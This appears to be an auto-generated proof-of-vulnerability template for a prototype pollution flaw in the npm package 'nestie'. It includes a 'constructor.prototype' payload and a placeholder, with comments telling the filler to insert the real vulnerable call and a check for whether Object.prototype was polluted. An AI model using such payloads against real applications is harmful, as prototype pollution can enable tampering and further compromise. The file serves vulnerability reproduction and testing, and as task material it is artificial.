// Auto-generated PoV skeleton for disp_GHSA-m7rg-8wvq-846v (CWE-1321)
// Package: nestie
// Vulnerability: CWE-1321 Prototype Pollution — missing guard on key 'constructor'
const target = require('nestie');

// _payload is pre-built for the 'constructor' attack vector.
// reaches Object.prototype via constructor.prototype chain
const _target = {};
const _payload = {"constructor": {"prototype": {"_dt_33ea6f5c": true}}};

// {{TRIGGER_CALL}}: replace this comment with the statement(s) that invoke the
// package's REAL vulnerable API so that Object.prototype['_dt_33ea6f5c'] becomes true.
// Use the exact export name and FULL call signature of the vulnerable function shown
// in the patch context above. Do NOT assume a 2-argument shallow call: many merge /
// assign / unflatten utilities only reach the nested object in a recursive ("deep")
// mode, which can require an extra argument or a specific argument order/form. Match
// the function's actual signature rather than a generic (_target, _payload) guess.
// DO NOT change _payload or the if() check below.
try {
{{TRIGGER_CALL}}
} catch (e) {}

if (({})._dt_33ea6f5c === true) {
    console.log("DELTATAINT_TRIGGERED");
} else {
    console.log("no_trigger");
}
